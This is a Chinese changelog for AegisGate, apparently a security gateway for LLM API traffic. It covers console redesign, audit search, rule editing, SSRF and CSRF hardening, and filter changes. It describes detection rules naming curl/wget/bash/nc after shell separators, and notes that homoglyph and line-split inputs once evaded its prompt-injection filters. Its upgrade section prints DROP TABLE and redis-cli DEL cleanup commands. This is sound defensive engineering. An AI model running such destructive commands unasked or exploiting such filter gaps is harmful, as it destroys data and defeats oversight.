- **错误提示收敛为一处**：409 / 403 CSRF / 429 / 5xx 各有可读中文说明。此前 403 会把后端的英文 `missing or invalid csrf token` 原样弹给用户，同一个 409 在配置页弹两条、在规则页弹一条

- **登录页**
  - 取密钥的提示改为两条可复制命令（裸机 / Docker）。此前只有一个相对路径 `config/aegis_gateway.key`，Docker 部署时它在容器里
  - 429 限流不再显示英文 `too many login attempts`
  - HTTP 访问下 `AEGIS_LOCAL_UI_SECURE_COOKIE=true` 导致 Cookie 被浏览器丢弃时，此前表现为「登录成功 → 弹回登录页 → 页面上什么都没有」。现在跳转前先验一次会话，失败时明确说明是哪个配置项

- **加载态与空态**：表格加载改用骨架行（`prefers-reduced-motion` 下不动画），空态直接带「注册 Token」/「添加值」/「添加规则」按钮

- **窄屏与键盘**
  - ≤720px 时顶栏按钮只留图标（保留 `aria-label`）。此前品牌加五个带文字的按钮撑破手机视口，整页出现横向滚动
  - ≤980px 的横向导航条右侧加渐变遮罩，暗示可横滑
  - 新增「跳到主内容」跳转链接；焦点样式在原有 glow 之外补 `outline` 兜底
  - 动作映射页保留搜索框（此前被整个隐藏），可按类别或威胁名过滤

- **Web 控制台改用 Apple HIG 设计系统**
  - 中性色由 `--text` / `--muted` 两级扩展为 **四级 label + 三级 fill + 独立 separator**：标题、正文、次要说明、占位符不再靠字号硬拉开层次
  - 深色模式补上 **elevation 层级**（页面 `#1C1C1E` / 卡片 `#2C2C2E` / 弹层 `#3A3A3C`）。此前 `--panel: #18181b` 是单层的，模态框与卡片同色，层次全靠边框撑
  - 语义色改用 Apple 系统色，且深浅两套各自取值：`#0071E3` / `#0A84FF`（accent）、`#248A3D` / `#30D158`、`#B25000` / `#FF9F0A`、`#D70015` / `#FF453A`
  - 字体改为 `-apple-system` → `SF Pro` → `PingFang SC` 栈；字号走 HIG 阶梯（largeTitle / title2 / title3 / headline / body / callout / footnote / caption），数字统一 `tabular-nums`
  - 四个控件替换：布尔开关 → **iOS Switch**（51×31 轨道 + 27 滑块 + 弹簧过渡）、视图切换 → **Segmented Control**、表格 → **Inset Grouped List**（整表一张圆角卡片、分隔线左侧内缩）、配置项 → 设置行式布局（标签与控件左右分列）
  - 按钮分三档：filled（主操作）/ tinted（次要）/ plain（第三级），破坏性操作用 tinted red。移除渐变填充、hover 位移与 `brightness()` 滤镜——Apple 的按压反馈是「变淡并回落」而非「浮起」
  - 动效统一到一条缓动曲线 `cubic-bezier(.32,.72,0,1)`；模态在窄屏改为从底部滑入的 sheet；`prefers-reduced-motion` 保护保留
  - 材质分三档（thin / regular / thick），顶栏模糊由 16px 提升到 30px 并加 `saturate(180%)`，模态遮罩改用材质而非纯黑蒙层
  - 圆角与间距成体系：控件 10 / 卡片 12 / 面板 16 / 模态 20；间距走 8pt 阶梯
  - 移除页面背景的靛蓝径向渐变，改为纯粹的 grouped 底色 —— 深度由 elevation 提供
  - 既有 CSS 变量名（`--bg` `--panel` `--line` `--text` `--muted` …）全部保留为新 token 的别名，本文件其余规则无需改动

- **可访问性修复**
  - 布尔开关补 `role="switch"` + `aria-checked`，状态不再只靠颜色（滑块位移同时表达）
  - 侧栏当前项补 `aria-current="page"`
  - 全部表头补 `scope="col"`（含 JS 动态生成的表头）
  - 分段控件补 `role="tablist"` / `role="tab"` / `aria-selected`
  - 所有可聚焦控件统一 `:focus-visible` 焦点环

### Fixed

- **重启失败后顶栏按钮永久停在「重启中…」**
  - `btn.querySelector("svg + span, svg ~ *") || (btn.textContent = "重启中…")` 两个选择器都匹配不到按钮里的纯文本节点，于是走 `textContent` 赋值，把 `<svg>` 一起冲掉；失败分支只恢复 `disabled`，不恢复文案和图标
  - 改为只更新独立的 `#restart-label`，失败时还原

- **Token 列表「豁免字段数」显示 `∞`**：未设置豁免时显示 `∞`，但实际语义是「豁免 0 个字段、全部参与脱敏」，与直觉相反。现在显示 `0`

- **带 `#` 锚点打开控制台会落在错的位置**：浏览器解析锚点时页面几乎还是空的，配置面板、规则工作台、精确值列表都在其后加载且都位于 `#tokens` / `#docs` 之上，锚点因此偏出数千像素。改为在页面稳定前重新应用锚点，用户一滚动即停止

- **连通性测试遇到 httpx 无法编码的主机名会返回 500**：`https://xn--/v1` 这类地址能通过 `urlparse` 校验，但 `idna` 会抛 `IDNAError`，而它不是 `httpx.HTTPError`。探测是诊断动作，现在返回可读的失败原因而不是 500

- **控制台改规则不再清空 `security_filters.yaml` 的注释**
  - `_save_rules_yaml()` 走 `yaml.safe_load` → `yaml.dump`，PyYAML 不保留注释，还会重排缩进与引号风格：从 UI 改一条正则会重写整个文件，**80 行注释全部消失**，并产生约 1250 行的 diff
  - 这些注释是安全策略的说明文档（哪些 pattern 在低误报面上保持启用、个别 pattern 的 ReDoS 注意事项等），静默丢失属于实打实的信息损失
  - 新增 `aegisgate/core/rules_editor.py`：规则的增 / 改 / 删以及 action_map 的动作修改，都以**行级文本补丁**的方式应用，只有目标规则所在的行会变，其余部分逐字节保持不变
  - 文本改 YAML 天然脆弱，因此补丁结果**从不被直接信任**：先重新解析，再与调用方期望的完整文档逐字段比对，只有完全一致才写入；否则退回原来的 dump 路径并打出告警（结果依然正确，只是注释会丢）
  - 删除规则时保留其后的空行与注释，避免顺带吃掉块之间的分隔
  - `regex` 值统一单引号，其余字段沿用文件既有风格

### Added

- **Web 控制台配置中心：全字段覆盖与「需重启」标注**
  - 修复：`security_level` / `enforce_loopback_only` / `trusted_proxy_ips` / `v2_block_internal_targets` 在配置页可编辑，但它们属于 `hot_reload._IMMUTABLE_FIELDS`，保存后运行时并未生效，页面却提示「已保存，配置已热重载」且把输入框回填成进程里的旧值
  - 配置项元数据新增 `requires_restart`（由 `_IMMUTABLE_FIELDS` 推导，不手工维护），`POST /__ui__/api/config` 返回 `restart_required` 列表；页面对这些字段展示「需重启」徽章与提示条，并提供「重启网关」按钮
  - 已写入 `.env` 但进程未采用的字段额外标注「待生效」，且回填 `.env` 中的新值而非内存旧值
  - 可编辑配置项从 58 项扩到 100 项（`Settings` 共 104 项，另 4 项按用途明确排除），新增 PostgreSQL、请求 HMAC 签名、公网闸门、Docker 上游、控制台会话、清理任务等分组
  - 分区从 3 个扩到 8 个（基础设置 / 存储与保留 / 限额与超时 / 安全策略 / 访问控制 / 协议转换与路由 / v2 代理 / 控制台）；分区、分组与面板均由后端元数据生成，新增字段无需改前端
  - 每个分区带搜索框，字段展示对应环境变量名与说明，`depends_on` 支持按依赖字段联动显隐
  - 新增 `float` 字段类型与 `min` / `max` 范围校验；`int` 字段接受 `600.0` 这类往返值但仍拒绝真正的小数
  - 敏感字段（`postgres_dsn` / `request_hmac_secret`）不再回显明文，仅返回掩码；提交空值表示保持不变，审计与响应中一律记为 `***`

- **Web 控制台审计日志检索**
  - 网关逐请求写入 `logs/audit.jsonl`（`risk_score` / `request_disposition` / `response_disposition` / `disposition_reasons` / `security_tags` / `enforcement_actions`），此前控制台自己也在往里写，却没有任何读取入口——「哪条请求被拦了、为什么」只能 SSH 上去 grep
  - 新增 `aegisgate/core/audit_query.py`：从文件尾部**反向分块读取**，最新记录在前，按字节游标翻页
    - 单次请求设有扫描字节上限（默认 8 MB），命中不足即返回 `budget_exhausted` 与游标，绝不整文件读入
    - 跨 chunk 边界的记录会被拼接还原，不会丢行或截断
    - 无匹配的筛选条件下游标仍严格前进，调用方不会空转
  - 新增端点：
    - `GET /__ui__/api/audit`：按时间区间 / 路由 / 处置 / 最低风险分 / 安全标签 / 全文关键词筛选，游标翻页
    - `GET /__ui__/api/audit/summary`：处置分布、风险分桶、Top 路由与安全标签；统计不完整时如实返回 `complete: false`
    - `GET /__ui__/api/audit/record/{request_id}`：按 request_id 精确查单条
    - `GET /__ui__/api/audit/export`：按当前筛选导出 JSONL / CSV，最多 5000 行；CSV 对以 `=` `+` `-` `@` 开头的单元格加前缀，避免表格软件把审计内容当公式执行
    - `GET /__ui__/api/dangerous_samples` 与 `/dates`：浏览按日期切分的危险响应样本；日期参数只能命中枚举出来的文件，不参与路径拼接
  - 控制台新增「审计日志」面板：筛选栏 + 概览卡片 + 行展开完整 JSON + 导出按钮；风险分按高/中/低着色，处置用语义色徽章
  - 前端代码放在独立的 `www/assets/audit.js`，不再往 1300 行的 `app.js` 里堆

- **Web 控制台规则工作台：全部规则组可管理 + 正则试验场**
  - 规则组由 `_RULES_SECTIONS` 硬编码 5 组改为**遍历 `security_filters.yaml` 自动发现**，控制台可管理的规则从 109 条（5 组）扩到 228 条（32 组）
  - 此前完全没有入口的规则组：`request_sanitizer`（33 条）、`sanitizer`（17 条）、`tool_call_guard`（14 条）、`rag_poison_guard`（13 条）、`post_restore_guard`（12 条）、`privilege_guard`（7 条）以及 `injection_detector` 的另外 5 组（19 条）
  - section id 改为点号路径（如 `request_sanitizer.leak_check_patterns`）；旧的 5 个 id 保留为别名，既有 API 调用与书签不受影响
  - 路径不可任意穿越：请求中的 section 只能命中服务端发现出来的枚举，标量节点与非规则列表一律 404
  - `tool_call_guard.parameter_rules` 以 tool+param 为标识而非 id，标记为只读：可查看，写操作返回 403
  - 规则的 `category` / `kind` 等元数据在编辑时不再被丢弃；表格列按规则实际字段动态生成
  - 新增 `POST /__ui__/api/rules_test` 正则试验场：给出每条样本的命中区间，UI 高亮显示
    - 匹配在**可终止的子进程**中执行（`aegisgate/core/regex_probe.py`），灾难性回溯的正则会被超时终止并如实告知作者，而不是拖死网关线程
    - 子进程刻意零加锁：正则在父进程编译好后传入，结果走裸 Pipe 而非带 feeder 线程的 Queue
    - 输入上限：正则 500 字符、样本 5 条、单条 2000 字符
  - 规则组树按过滤器分组并显示条数；规则组与规则各有搜索框

- **Web 控制台并发保护与交互反馈**
  - 规则 YAML、`config/.env`、compose 文件、精确值列表都是「读全量 → 改内存 → 整体写回」，写入本身原子但**没有版本校验**：两个标签页各自打开规则页，A 加规则、B 删规则，后保存的一方会静默覆盖前者，而规则会立即热重载——等于安全策略被无声回滚
  - 新增 `aegisgate/core/ui_etag.py`：上述四类资源的 GET 返回基于文件内容的 `ETag`，写请求携带 `If-Match` 时校验，不匹配返回 `409 etag_mismatch` 并回传当前 `current_etag` 供客户端刷新重放
  - `If-Match` **有则校验、无则放行**：既有 API 调用与脚本行为不变；控制台始终携带，因此始终受保护
  - `rules` 与 `rules_action_map` 共用同一份 YAML 的校验值，一方写入会使另一方的 `If-Match` 失效
  - 精确值脱敏的按序号删除也纳入校验——过期视图里删「第 3 条」原本会删掉此刻恰好排在第 3 位的值
  - 兼容 `*`、无引号、`W/` 弱校验前缀以及逗号分隔的多值 `If-Match`
  - 新增 `www/assets/ui-kit.js`：toast 提示与自绘确认/信息对话框，替换全部 17 处 `window.alert` / `window.confirm`
    - 破坏性操作（删除 Token / 删除规则 / 清除统计 / 重启网关）使用红色危险样式，且默认焦点落在「取消」，回车不会误触发
    - 更换密钥要求手动键入密钥类型名才能提交
    - Token 注册与更新结果改为带「复制」按钮的对话框，不再让人从 `alert` 里手抄 base_url
    - 对话框自带焦点陷阱、Esc 关闭、`aria-modal`
  - 写冲突不再表现为一句失败文案：提示「已被其他会话修改」并自动重新加载受影响的视图

- **关键安全模块的直接测试（P14）**
  - `util/ip_safety.py`：内网/保留地址判定（含 IPv4-mapped IPv6）、DNS rebinding（域名过检但解析指向内网）、多记录应答中混入内网地址、解析失败 fail-closed
  - `core/security_boundary.py`：HMAC 签名验证（`sha256=` 前缀、篡改、错密钥）、nonce 重放窗口、Redis nonce 后端不可用时 fail-closed
  - 请求边界中间件：HMAC 缺头/错签名/时间戳越窗（含未来时间）/时间戳非法/密钥为空，UI 会话过期、会话指纹绑定、CSRF 缺失与错值、跨会话 CSRF、非 loopback 来源拒绝、登录限流的每 IP 配额边界
  - `adapters/v2_proxy`：allowlist 精确与后缀匹配、留空即拒绝、目标 IP pinning 与 SNI/Host 绑定、解析结果指向内网时拒绝
  - `storage/crypto.py` 与 `storage/redis_store.py`：映射加解密往返、非法密文、轮换后旧密钥仍可解、密钥文件 0600 权限、映射存取与一次性消费契约
  - `gateway_ui_routes.py`：登录正负例、规则 CRUD 全生命周期、Fernet 密钥轮换
  - `filters/`：privilege / rag_poison / tool_call / anomaly 四个过滤器的直接单测
  - 测试内固定了 DNS 解析器与 Redis 客户端，安全用例不依赖真实网络或真实 Redis


- **本地 UI 访问范围收紧**：新增 `AEGIS_LOCAL_UI_ALLOW_INTERNAL_NETWORK` 配置项（默认 `false`）
  - 默认仅允许 loopback（127.0.0.1 / ::1）访问 UI，内网 IP 被拒绝
  - 显式设置为 `true` 时恢复此前行为（允许 RFC1918 内网访问）
  - 属于不可变字段（immutable），变更需重启生效

- **v2 SSRF 防护增强：DNS 解析检查**
  - 新增 `_resolve_target_ips()` 异步 DNS 解析，阻止域名解析到内网/私有 IP 的请求
  - DNS 解析失败时采用 fail-closed 策略（阻断请求），防止 DNS rebinding 攻击
  - `_is_ssrf_target()` 和 `_extract_target_url()` 改为 async，避免同步 DNS 阻塞事件循环


- **流式回归缺口补齐（A7 / P14 前置）**
  - 扩展既有 `test_streaming_router.py`，补「独立终止帧 + 末块危险载荷」（chat/responses 标 xfail 留给 B1）以及 generic 五形态基线；messages 终止帧按代码现状写为绿（并不刷空 holdback）
  - 记录 messages / generic 在 EOF 无 `[DONE]` 时没有恢复分支的当前行为，供后续 B9' 立项


- **过滤模式（Filter Mode）**：token 路径支持 `__redact` 和 `__passthrough` 后缀，按需切换过滤行为
  - `token__redact`：仅执行脱敏过滤器（`exact_value_redaction` / `redaction` / `restoration`），跳过安全检测
  - `token__passthrough`：跳过所有过滤器，请求/响应直接转发
  - 无效模式名返回 `400 invalid_filter_mode`
  - 审计日志记录 `filter_mode:redact` / `filter_mode:passthrough` 安全标签
  - 端口路由同样支持：`/v1/__gw__/t/8317__redact/...`

- **请求统计仪表盘**：新增 `GET /__ui__/api/stats` 端点和 UI 统计页面
  - 线程安全的内存统计收集器，按小时分桶，保留 7 天
  - 追踪 5 个维度：总请求、脱敏替换次数、危险内容替换、拦截、穿透
  - UI 页面包含汇总卡片 + 按小时/按天表格，支持刷新


- **电脑/基础设施信息 PII 脱敏（请求侧，宽松模式）**
  - 新增 9 个 field-labeled 模式：SYS_HOSTNAME、SYS_USERNAME、SYS_OS_VERSION、SYS_KERNEL、SYS_HOME_PATH、SYS_ENV_VAR、SYS_DOCKER_ID、SYS_K8S_RESOURCE、SYS_INTERNAL_URL
  - 仅匹配 `field: value` / `field=value` 格式（如 `hostname: prod-web-01`），避免普通提及误报
  - SYS_HOME_PATH 和 SYS_INTERNAL_URL 无需字段标签，直接匹配路径/URL 格式

---

### Breaking Changes

- **公网上游白名单旁路默认关闭**
  - `AEGIS_UPSTREAM_WHITELIST_URL_LIST` 命中后仍会**整体旁路请求与响应双侧管道（含 PII 脱敏）**；文档此前写「仅跳过响应侧」是错的，现已对齐
  - 新增 `AEGIS_ALLOW_PUBLIC_UPSTREAM_WHITELIST`（默认 `false`，热重载不可变）。公网客户端命中白名单时不再旁路，回落正常过滤管道。内网客户端与未设 `client_is_internal` 的既有调用保持旁路
  - 公网部署若仍需对白名单上游明文转发，须显式设 `AEGIS_ALLOW_PUBLIC_UPSTREAM_WHITELIST=true` 并重启


- **反代 XFF 内网判定收紧（默认开启）**
  - 新增 `AEGIS_XFF_STRICT_INTERNAL`（默认 `true`，热重载不可变，需重启）。存在 `X-Forwarded-For` 且直连 IP 不在 `AEGIS_TRUSTED_PROXY_IPS` 时，admin、默认上游 `/v1`、以及 `/__ui__` 一律按公网处理
  - **只影响同时满足这 4 个前提的部署**：① 设了 `AEGIS_UPSTREAM_BASE_URL` ② 客户端走非 token `/v1/...` ③ 未带 `X-Aegis-Proxy-Token` ④ 未设 `AEGIS_TRUSTED_PROXY_IPS`。参考 Caddy 配置里 admin 本就不经公网；带 proxy token 的 `/v1` 不受影响
  - **代码回滚**：`AEGIS_XFF_STRICT_INTERNAL=false` 并重启，回到旧的 admin / 默认 `/v1` / UI 判定。数字 token 与 `__passthrough` 在 A3 之前就已经有 XFF 降级，开关不会放宽它们
  - **配置回滚**：若已设置 `AEGIS_TRUSTED_PROXY_IPS`，该开关**回滚不了**它对 `_real_client_ip`（7 处）和 `_is_trusted_proxy`（1 处，含 UI 限流键）的影响。回退办法是清空该变量并重启


- **删除无效配置 `AEGIS_ENABLE_THREAD_OFFLOAD`（P11 / B6）**
  - 该字段从未接线，Web UI 可切换但不生效。`Settings` 为 `extra="ignore"`，旧 `.env` 里残留此键不会导致启动失败
  - 历史 CHANGELOG 条目保留，不改


- **HTTP 走私正则会定点改写现网 `config/security_filters.yaml`**
  - Docker 挂载下该文件是 Web UI 规则 CRUD 的目标，`init_config` 从不整文件覆盖。升级后启动时只替换三段 `command_patterns` 里 id 为 `http_smuggling_*` / `web_http_smuggling_*` 的 regex，其余自定义规则原样保留
  - 改写前另存 `security_filters.yaml.bak-<UTC>`。回滚 = 把备份拷回该路径并回退镜像。`config/*.yaml.bak-*` 已加入 `.gitignore`，避免 `git add -A` 带走含用户规则的备份
  - YAML 顶层 `version:` 现为 `3`（仅作标记；迁移按规则 id，不按版本号门控）

- **清理 yes/no 确认流程的最后残留**
  - 删除 `ConfirmationCacheTask`、`clear_pending_confirmations_on_startup()`、三个存储后端的 `prune_pending_confirmations()` / `clear_all_pending_confirmations()`，以及 `pending_confirmation` 建表语句。写入方在更早的版本就已删除，这些只剩清理旧数据的作用
  - 后台任务改名为 `MappingPruneTask`（`aegisgate/core/mapping_prune_task.py`），只负责脱敏映射的保留期清理
  - 删除 `aegisgate/adapters/relay_compat/mapper.py`（无调用方）与 `scripts/redeploy.sh`（内容已随 compose 叠加文件失效）

  **移除的配置项**（`Settings` 为 `extra="ignore"`，旧 `.env` 里的残留键不会导致启动失败）

  | 环境变量 | 说明 |
  |----------|------|
  | `AEGIS_ENABLE_PENDING_PRUNE_TASK` | **改名**为 `AEGIS_ENABLE_MAPPING_PRUNE_TASK`。注意：此前显式设为 `false` 关闭后台清理的部署，升级后该值被忽略，映射清理任务会重新启用 |
  | `AEGIS_PENDING_PRUNE_INTERVAL_SECONDS` | 已无消费者；映射清理周期由 `AEGIS_MAPPING_PRUNE_INTERVAL_SECONDS` 单独控制 |
  | `AEGIS_CLEAR_PENDING_ON_STARTUP` | 启动清理逻辑已删除 |
  | `AEGIS_MAX_PENDING_PAYLOAD_BYTES` | 一并从 Web UI 配置页移除 |
  | `AEGIS_CONFIRMATION_TTL_SECONDS` | 已无消费者 |
  | `AEGIS_CONFIRMATION_EXECUTING_TIMEOUT_SECONDS` | 已无消费者 |
  | `AEGIS_REDIS_PENDING_SCAN_BATCH_SIZE` | 已无消费者 |
  | `AEGIS_REDIS_PENDING_SCAN_MAX_ENTRIES` | 已无消费者 |

  **移除的可观测性接口**

  - Prometheus gauge `aegisgate_pending_confirmations` 与 `aegisgate.observability.set_pending_confirmations()` 一并删除。引用该指标的 Grafana 面板/告警规则会变成无数据，需要自行摘除

  **遗留数据需要手工清理**

  本次没有附带 DROP/迁移脚本。从很早的版本一路升级上来的实例，可能还留有确认记录（含 `pending_request_payload`，即原始请求体）；清理入口已经删除，这些数据不会再被自动回收。确认无用后按存储后端执行：

  ```sql
  -- SQLite / PostgreSQL
  DROP TABLE IF EXISTS pending_confirmation;
  ```

  ```bash
  # Redis（前缀为 AEGIS_REDIS_KEY_PREFIX，默认 aegisgate）
  redis-cli --scan --pattern 'aegisgate:pending:*' | xargs -r redis-cli DEL
  ```

- **移除 Token 映射中的 `gateway_key` 字段**
  - `gw_tokens.json` 不再包含 `gateway_key`，每个 token 仅绑定 `upstream_base` + `whitelist_key`
  - 同一 `upstream_base` 只保留一个 token（此前按 `upstream_base + gateway_key` 组合去重）
  - `/__gw__/register`、`/__gw__/add`、`/__gw__/remove`、`/__gw__/lookup`、`/__gw__/unregister` 等管理端点不再将请求体中的 `gateway_key` 写入映射或用于匹配 token（管理端点仍需要 `gateway_key` 做身份认证）
  - `register()`、`find_token()`、`update()`、`update_and_rename()` 的 `gateway_key` 参数已废弃，传入时忽略
  - UI Token 管理表格和编辑弹窗移除「网关密钥」列

- **移除默认管理密码 `admin123`**
  - 本地 UI 登录不再接受一次性默认密码，始终使用 `config/aegis_gateway.key` 文件内容
  - 删除 `_is_admin_initialized()` / `_mark_admin_initialized()` 和 `.admin_initialized` 标记文件机制

### Changed

- **`AEGIS_STORAGE_FAILURE_ACTION=forward` 默认对未登记的请求侧过滤器 fail-closed（P12 / B6）**
  - 这是预防性加固，不是修复一条现存的 fail-open：今天 6 个请求侧过滤器都已在 critical 名单里，`:111` 的 `continue` 不可达
  - 未登记的新请求侧过滤器在 forward 模式下不再被静默跳过；forward 只豁免映射/审计持久化失败


- **清理未接线的死代码与恒 0 指标（P11）**
  - 删除无调用方的 `SemanticAnalyzer`（保留 `SemanticServiceClient` 与 TF-IDF 离线实验资产，下架需产品决策）
  - 删除 `core/registry.py`、`FilterRejectedError`、无调用方的 `coerce_chat_stream_to_messages_stream`，以及 `storage/_helpers.py` 中未使用的 `json_dumps` / `json_loads` / `to_int`（`LRUMappingCache` 保留）
  - 删除从未在热路径上报的 Prometheus 指标与包装函数：`aegisgate_filter_hits_total`、`aegisgate_pipeline_duration_seconds`、`aegisgate_confirmations_total`、`aegisgate_upstream_errors_total`，以及 `emit_counter` / `traced`
  - `system_prompt_guard` / `untrusted_content_guard` **默认仍关闭**：未写入 `default.yaml` / `strict.yaml`。内置缺省策略与 `default.yaml` 对齐，避免策略文件缺失时悄悄启用 `untrusted_content_guard`。两者仍须同时出现在策略 YAML **并且**对应 feature flag 为 true 才会运行


- **Messages→Responses 隐私默认与参数保真（P10 + P7 H5）**
  - compat 映射显式设 `store: false`，避免 OpenAI 侧默认持久化对话
  - `stop_sequences` 映射为 `stop`；`top_k` 无 Responses 对应参数，显式丢弃而非透传（上游 payload 走黑名单过滤，透传会让原本可用的请求变 400）；`thinking` / `redacted_thinking` 块跳过，不再落成 `[NON_TEXT_PART]`
  - Anthropic `tool_choice` 按表映射到 Responses（`any` → `auto` 并打 tag，**不等于** `required`；`tool`+name → `{type:function,name}`；未知取值 → `auto` + tag）。Responses→Chat 把 flat `{type:function,name}` 转成 Chat 嵌套 `function`
  - Chat→Responses rename 补 `max_completion_tokens→max_output_tokens`；`parallel_tool_calls` 不再当作 Responses-only 从 Chat 方向剥掉
  - **意图确认**：Chat 方向把 `reasoning` 透传给能接受它的上游（如 Azure 变体）；仅当 dict 内全部为 `None` 时仍丢弃空对象


- **统一文本归一化（P8 M-2/M-3）**
  - 新增 `aegisgate/util/text_normalize.py`：NFKC + confusable 折叠 + 不可见/BIDI 剥离 + 小写 + 空白折叠
  - 打分型过滤器（`injection_detector` / `privilege_guard` / `rag_poison_guard` / `anomaly_detector` / `tool_call_guard`）在归一化文本上匹配，同形字与换行拆分不再绕过
  - `rag_poison_guard` 规则编译补 `re.DOTALL`
  - 改写型（`request_sanitizer` / `output_sanitizer`）在归一化后检测；原文能匹配时仍对原文 `sub`，仅归一化命中时整段替换为占位符，**不会**把 NFKC/小写后的文本写回转发载荷


- **热重载原子化与 store swap 条件化（P9）**
  - `reload_settings` 先构造完整 `Settings`，再一次 `__dict__.update` 写入可变字段；后续步骤失败则回滚快照，避免半新旧配置
  - `reload_runtime_dependencies` 仅在存储相关字段变化时 `swap()`；只改日志级别不再 churn 后端
  - `_retired_backends` 上限 8，超限 `close()` 最老后端，并打 INFO 记录当前退役数量（不引入 TTL 回收）
  - SQLite 迁移补 `created_at = 0` 回填；prune 后重置 LRU；三后端共用 `MIN_MAPPING_TTL_SECONDS = 300`
  - 热重载后调度关闭共享 upstream HTTP client，超时/连接数变更无需整进程重启



- **CI 覆盖率 / 版本矩阵 / 测试入库（A6 / P14）**
  - 覆盖率门槛拆成独立的 `coverage report` 步骤：跑测试那步保留 `--cov-fail-under=0`，只对测试失败 gating；门槛检查单独 `continue-on-error`，先拿到真实数字再决定是否把 50 写成硬门槛，不主动下调已声明值。`continue-on-error` 不再盖在测试步骤上，否则 3.12 的测试失败会被吞掉
  - CI Python 矩阵补入 `3.11`，与 `Dockerfile` 的 `python:3.11-slim` 对齐
  - 删除 `.gitignore` 对 `aegisgate/tests/*` 的白名单机制（此前新增测试默认被忽略，零测试仍绿灯）。Detect tests 在找不到 `test_*.py` 时直接失败
  - 把 `OPTIMIZATION_PLAN.md` 列入内部报告忽略段，避免审计方案随 `git add -A` 进入公开仓库


- **Token 生成改为纯字母数字**（`a-zA-Z0-9`），不再包含 `-` `_` 符号，避免与 `__` 过滤模式分隔符冲突


- **过滤规则降敏（降低误报率）**
  - `dangerous_param_patterns`：`&&`/`;`/`||`/`` ` `` 裸匹配 → 必须后跟危险命令（curl/wget/bash/sh/nc 等）
  - `python`/`perl`/`ruby`/`php` → 仅在 `-c`/`-e` 内联执行标志时触发
  - `semantic_approval_patterns`：`delete`/`drop` 裸词 → 仅匹配完整短语如 `drop table`
  - `privilege_escalation`：`读取配置`/`read config` 过宽 → 收窄为 `系统配置`/`system file` 等
  - `tool_call_injection`：severity 9→6，action block→review，从 non-reducible 移除
  - `obfuscated`：从 non-reducible 移除（讨论编码原理时可降分）
  - non-reducible 类别：5→3（仅保留 system_exfil, unicode_bidi, spam_noise）
  - > **已过期**：上面三条对 `tool_call_injection` / `obfuscated` 的降敏，已被后续的 P1 安全审计修复撤销——severity 恢复 `9`、action 恢复 `block`，两者都加回 non-reducible。该修复当时只落到 `config/` 副本，包内副本一直停在降敏后的值，直到本次合并两份 YAML 时才同步过去（见上方 `### Security` 首条）。当前 `non_reducible_categories` 是 5 项：`system_exfil`、`obfuscated`、`unicode_bidi`、`tool_call_injection`、`spam_noise`。本条其余降敏（`dangerous_param_patterns`、`python`/`perl` 等、`semantic_approval_patterns`、`privilege_escalation`）仍然有效。

### Fixed

- **messages 路由扫描并清洗 `tool_use` 危险载荷（P7 H4 / B4'）**
  - `InternalResponse.tool_call_content` 本来就能从 Anthropic `content[].input` 取值，但 sanitizer 只改 `output_text`：命中若只在 tool_use 里，处置仍是 allow，原始 `input` 原样返回
  - sanitizer 在 tool_call_content-only 命中时改为 `sanitize`；`patch_messages_content_block` 清洗 `tool_use.input`
  - 流式 `content_block_delta.partial_json` 进入扫描窗口，并随 probe 的 `tool_calls` metadata 交给 `tool_call_content`


- **EOF 无 `[DONE]` 时不再把已刷出的流式正文再播一遍（P7 H2 / B9）**
  - chat 恢复分支此前会先刷出 holdback，再把整个 `stream_window` 放进合成 chunk，客户端看到重复正文
  - 抽共享 helper `_eof_recovery_replay_text`：已发出或即将刷出内容时只补断开提示；responses 有正文时本就走 finalize-only，空流仍只补提示
  - 不给 messages / generic 新增 EOF 恢复（B9'，本轮不做）


- **流式尾部探测改为按探测边界推进（P4 / B1）**
  - `_needs_final_stream_probe` 不再要求 holdback 仍非空，改为比较 `chunk_count` 与上次探测过的内容块
  - chat / responses 在独立终止帧刷出 holdback **之前**补跑一次响应管道探测，避免末 1–3 块未扫描即外发
  - generic 流式路径补齐与另外三条对齐的 holdback（`_STREAM_BLOCK_HOLDBACK_EVENTS`）和尾部探测
  - messages 路径的 `content_block_*` / `message_*` 本就不会整缓冲刷出，行为保持；共享判据避免再分叉一份实现


- **stats 优雅关闭死锁（A4 / P6）**
  - `_persist_async` 在队列满时 `get_nowait()` 丢弃旧快照却不调用 `task_done()`，`Queue` 的 unfinished 计数永久 +1，`flush()` 里的 `join()` 永不返回，lifespan 关闭挂死
  - 丢弃项出队后立即 `task_done()`；与 worker `finally` 里的 `task_done()` 不重叠（worker 从未拿到被丢弃的项）

- **后台 worker 双启动竞态（A5 / P9）**
  - `ensure_worker_thread` 原先按值接收 `worker`，锁内复查的是过期局部值；并发首启可拉起两个非 daemon 线程，关闭只发一个哨兵，另一个永阻塞在 `queue.get()`
  - 改为在锁内通过 getter/setter 读写当前全局（或实例）持有的线程，赋值发生在 `start()` 之后、放锁之前

- **占位符往返守卫对含数字 PII id 失明（B3 / P8 M-1）**
  - `placeholder_regex` 的 kind 段从 `[A-Z_]+` 改为 `[A-Z0-9_]+`，否则 `IPV4` / `IPV6` 等占位符无法被 `findall` 识别，volume / partial / exfil 三个守卫全部失明，真实值仍被字符串替换还原
  - 三份副本同步：YAML 运行时值、`security_rules.py` 代码默认、`restoration.py` 缺 key 时的兜底字面量

- **上游 400 错误：tool name 包含非法字符**
  - OpenAI Responses API 要求 `input[].name` 匹配 `^[a-zA-Z0-9_-]+`，包含中文等字符时被拒绝
  - 在 `_sanitize_responses_input_for_upstream` 中对 `function_call` / `function` / `function_call_output` 类型的 `name` 字段做合规清洗（非法字符替换为 `_`）
  - 非函数类型的 `name` 字段（如用户名）保持不变


- **[Critical] tool_call_guard `review` 动作在流式模式下被当作 `block` 处理**
  - `_stream_block_reason()` 只要检测到 `tool_call_violation` 标签就触发流阻断，不区分 `block`/`review`
  - 导致 `apply_patch`、`write` 等编码工具的正常 tool call 被整体替换为 `【AegisGate已处理危险疑似片段】`
  - 修复：仅在 `tool_call_guard:*:block` 动作存在时才触发流阻断，`review` 动作不再阻断流

- **tool_call_guard 对编码工具参数的误拦截**
  - `apply_patch` 等工具的参数是代码/diff 内容，其中可能包含看起来像危险命令的文本
  - 新增 `_CODE_CONTENT_TOOLS` 白名单（25+ 编码工具），跳过 `dangerous_param_patterns` 扫描
  - `dangerous_param` action 从 `block` 降为 `review`，避免过度拦截
  - > **已过期**：常量现名为 `_FILE_WRITE_CONTENT_TOOLS`（11 项），且**不再**跳过全部 `dangerous_param_patterns`，只跳过 `sensitive_file_access` / `path_traversal` / `ssh_key_access` 三条路径引用类规则，执行类危险参数扫描仍然运行。另有独立的 `_READ_ONLY_CONTENT_TOOLS`。当前行为见 README_zh §1.3。
